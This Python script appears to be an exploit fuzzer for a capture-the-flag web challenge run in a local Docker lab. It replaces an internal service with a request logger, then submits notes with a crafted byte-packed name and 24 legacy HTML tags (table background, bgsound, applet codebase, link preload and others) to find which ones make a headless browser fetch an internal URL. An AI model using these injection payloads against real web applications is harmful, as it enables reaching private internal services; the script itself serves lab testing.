#!/usr/bin/env python3
from __future__ import annotations

import json
import os
import shlex
import struct
import subprocess
import time
import urllib.error
import urllib.parse
import urllib.request
from pathlib import Path


ROOT = Path(__file__).resolve().parent
BASE = f"http://127.0.0.1:{os.environ.get('APP_PORT', '28080')}"
CONTAINER = "xdd-codex08-local"
LOG_PATH = "/tmp/codex48_private_hits.log"


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


OPENER = urllib.request.build_opener(NoRedirect)


def run(cmd: list[str], **kwargs) -> subprocess.CompletedProcess[str]:
    env = dict(os.environ)
    env.setdefault("DOCKER_HOST", f"unix://{Path.home()}/.colima/default/docker.sock")
    return subprocess.run(cmd, text=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE, env=env, **kwargs)


def docker_exec(script: str, timeout: int = 30) -> subprocess.CompletedProcess[str]:
    return run(["docker", "exec", CONTAINER, "bash", "-lc", script], timeout=timeout)


def ensure_stack() -> None:
    ps = run(["docker", "ps", "--filter", f"name=^{CONTAINER}$", "--format", "{{.Names}}"], timeout=10)
    if CONTAINER in ps.stdout.splitlines():
        return
    env = dict(os.environ)
    env["APP_PORT"] = os.environ.get("APP_PORT", "28080")
    env["REVIEW_PORT"] = os.environ.get("REVIEW_PORT", "28081")
    env.setdefault("DOCKER_HOST", f"unix://{Path.home()}/.colima/default/docker.sock")
    p = subprocess.run(["bash", str(ROOT / "02_build_run_local_stack.sh")], cwd=ROOT, text=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE, env=env, timeout=180)
    if p.returncode != 0:
        raise RuntimeError(f"stack failed\n{p.stdout[-4000:]}\n{p.stderr[-4000:]}")


def install_private_logger() -> None:
    pre = docker_exec(
        "grep -q codex48_private_logger_body /opt/private_service/service.py && "
        "python3 - <<'PY'\n"
        "import socket\n"
        "s=socket.socket(); s.settimeout(1); s.connect(('127.0.0.1', 9100)); s.close()\n"
        "PY",
        timeout=3,
    )
    if pre.returncode == 0:
        return
    logger_py = r"""from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
LOG = "/tmp/codex48_private_hits.log"
class H(BaseHTTPRequestHandler):
    def log_message(self, fmt, *args): pass
    def do_GET(self):
        with open(LOG, "a") as f:
            f.write(f"{self.command} {self.path} Origin={self.headers.get('Origin','')} Dest={self.headers.get('Sec-Fetch-Dest','')} Mode={self.headers.get('Sec-Fetch-Mode','')}\n")
        body = b"NHNC{codex48_private_logger_body}"
        self.send_response(200)
        self.send_header("Access-Control-Allow-Origin", self.headers.get("Origin", "*"))
        self.send_header("Content-Type", "text/plain; charset=utf-8")
        self.send_header("Content-Length", str(len(body)))
        self.send_header("Cache-Control", "no-store")
        self.end_headers()
        self.wfile.write(body)
ThreadingHTTPServer(("127.0.0.1", 9100), H).serve_forever()
"""
    cmd = (
        "cat > /opt/private_service/service.py <<'EOF_C48'\n"
        + logger_py
        + "\nEOF_C48\n"
        f": > {shlex.quote(LOG_PATH)}\n"
        "python3 - <<'PY'\n"
        "import os, signal\n"
        "for pid in os.listdir('/proc'):\n"
        "    if not pid.isdigit() or int(pid) == os.getpid():\n"
        "        continue\n"
        "    try:\n"
        "        cmd = open(f'/proc/{pid}/cmdline', 'rb').read().replace(b'\\0', b' ')\n"
        "    except OSError:\n"
        "        continue\n"
        "    if b'python3 /opt/private_service/service.py' in cmd:\n"
        "        os.kill(int(pid), signal.SIGTERM)\n"
        "PY\n"
        "for i in $(seq 1 25); do python3 -c \"import socket; s=socket.socket(); s.settimeout(0.1); s.connect(('127.0.0.1',9100))\" >/dev/null 2>&1 || break; sleep 0.1; done\n"
        "nohup python3 /opt/private_service/service.py >/tmp/codex48_private.out 2>/tmp/codex48_private.err &\n"
        "for i in $(seq 1 50); do python3 -c \"import socket; s=socket.socket(); s.settimeout(0.2); s.connect(('127.0.0.1',9100)); s.close()\" && exit 0 || true; sleep 0.2; done\n"
        "cat /tmp/codex48_private.err 2>/dev/null || true\n"
        "exit 1\n"
    )
    p = docker_exec(cmd, timeout=15)
    if p.returncode == 0:
        return
    for _ in range(20):
        check = docker_exec("python3 - <<'PY'\nimport socket\ns=socket.socket(); s.settimeout(1); s.connect(('127.0.0.1', 9100)); s.close()\nPY", timeout=3)
        if check.returncode == 0:
            return
        time.sleep(0.2)
    raise RuntimeError(f"private logger install failed stdout={p.stdout!r} stderr={p.stderr!r}")


def clear_hits() -> None:
    docker_exec(f": > {shlex.quote(LOG_PATH)}", timeout=3)


def read_hits() -> list[str]:
    p = docker_exec(f"cat {shlex.quote(LOG_PATH)} || true", timeout=3)
    return [line for line in p.stdout.splitlines() if line.strip()]


def req(path: str, data: bytes | None = None, headers: dict[str, str] | None = None):
    request = urllib.request.Request(BASE + path, data=data, headers=headers or {})
    try:
        with OPENER.open(request, timeout=10) as res:
            return res.status, dict(res.headers), res.read(1_000_000)
    except urllib.error.HTTPError as exc:
        return exc.code, dict(exc.headers), exc.read(1_000_000)


def raw_name() -> bytes:
    return b"''''" + struct.pack("<H", 0x1800)


def create_raw_note(markup: str, slot: str) -> str:
    body = b"&".join([
        b"name=" + urllib.parse.quote_from_bytes(raw_name()).encode(),
        b"memo=",
        b"slot=codex48-" + urllib.parse.quote(slot).encode(),
    ])
    status, headers, body_bytes = req("/draft.php", body, {"Content-Type": "application/x-www-form-urlencoded"})
    loc = headers.get("Location", "")
    if status != 303 or "id=" not in loc:
        raise RuntimeError(f"draft failed {slot}: {status} {loc!r} {body_bytes[:200]!r}")
    return loc + "&" + urllib.parse.urlencode({"carry": markup})


def run_firefox(path: str, timeout: int = 4) -> str:
    url = "http://127.0.0.1:8080" + path
    cmd = f"""
set -euo pipefail
profile="$(mktemp -d /tmp/codex48-legacy.XXXXXX)"
timeout {timeout}s firefox-esr --headless --new-instance --no-remote --profile "$profile" \
  --screenshot /tmp/codex48_legacy.png {shlex.quote(url)} \
  >/tmp/codex48_legacy.out 2>/tmp/codex48_legacy.err || true
sleep 0.3
cat /tmp/codex48_legacy.out /tmp/codex48_legacy.err || true
rm -rf "$profile"
"""
    p = docker_exec(cmd, timeout=timeout + 6)
    return (p.stdout + p.stderr)[-800:]


def cases() -> list[tuple[str, str]]:
    def u(label: str) -> str:
        return f"http://127.0.0.1:9100/archive/receipt?case={urllib.parse.quote(label)}"
    labels = [
        ("td-background", lambda l: f'<table><tr><td background="{u(l)}">x</td></tr></table>'),
        ("th-background", lambda l: f'<table><tr><th background="{u(l)}">x</th></tr></table>'),
        ("body-background-nested", lambda l: f'<body background="{u(l)}">x</body>'),
        ("bgsound-src", lambda l: f'<bgsound src="{u(l)}">'),
        ("frame-src", lambda l: f'<frameset><frame src="{u(l)}"></frameset>'),
        ("layer-src", lambda l: f'<layer src="{u(l)}">x</layer>'),
        ("ilayer-src", lambda l: f'<ilayer src="{u(l)}">x</ilayer>'),
        ("xml-src", lambda l: f'<xml src="{u(l)}"></xml>'),
        ("applet-codebase", lambda l: f'<applet codebase="{u(l)}" code="x"></applet>'),
        ("applet-archive", lambda l: f'<applet archive="{u(l)}" code="x"></applet>'),
        ("object-codebase", lambda l: f'<object codebase="{u(l)}" classid="x"></object>'),
        ("video-src-attr", lambda l: f'<video src="{u(l)}"></video>'),
        ("audio-src-attr", lambda l: f'<audio src="{u(l)}"></audio>'),
        ("link-preload-font", lambda l: f'<link rel="preload" as="font" crossorigin href="{u(l)}">'),
        ("link-preload-audio", lambda l: f'<link rel="preload" as="audio" href="{u(l)}">'),
        ("link-preload-video", lambda l: f'<link rel="preload" as="video" href="{u(l)}">'),
        ("link-preload-track", lambda l: f'<link rel="preload" as="track" href="{u(l)}">'),
        ("link-preload-worker", lambda l: f'<link rel="preload" as="worker" href="{u(l)}">'),
        ("link-preload-document", lambda l: f'<link rel="preload" as="document" href="{u(l)}">'),
        ("link-prefetch", lambda l: f'<link rel="prefetch" href="{u(l)}">'),
        ("link-prerender", lambda l: f'<link rel="prerender" href="{u(l)}">'),
        ("link-next", lambda l: f'<link rel="next" href="{u(l)}">'),
        ("link-search", lambda l: f'<link rel="search" type="application/opensearchdescription+xml" href="{u(l)}">'),
        ("input-file-webkitdirectory", lambda l: f'<input type="file" webkitdirectory src="{u(l)}">'),
    ]
    return [(label, maker(label)) for label, maker in labels]


def main() -> int:
    ensure_stack()
    install_private_logger()
    results = []
    for label, markup in cases():
        clear_hits()
        loc = create_raw_note(markup, label)
        ff = run_firefox(loc)
        results.append({"label": label, "location": loc, "hits": read_hits(), "firefox_tail": ff})
    report = {
        "base": BASE,
        "results": results,
        "hit_labels": [r["label"] for r in results if r["hits"]],
    }
    (ROOT / "48_legacy_html_autorequest_fuzzer.json").write_text(json.dumps(report, indent=2, sort_keys=True))
    lines = ["# legacy html autorequest fuzzer", f"base={BASE}"]
    for row in results:
        lines.append(f"{row['label']}: hits={row['hits']}")
    lines.append("hit_labels=" + json.dumps(report["hit_labels"]))
    (ROOT / "48_legacy_html_autorequest_fuzzer.out").write_text("\n".join(lines) + "\n")
    print("\n".join(lines))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
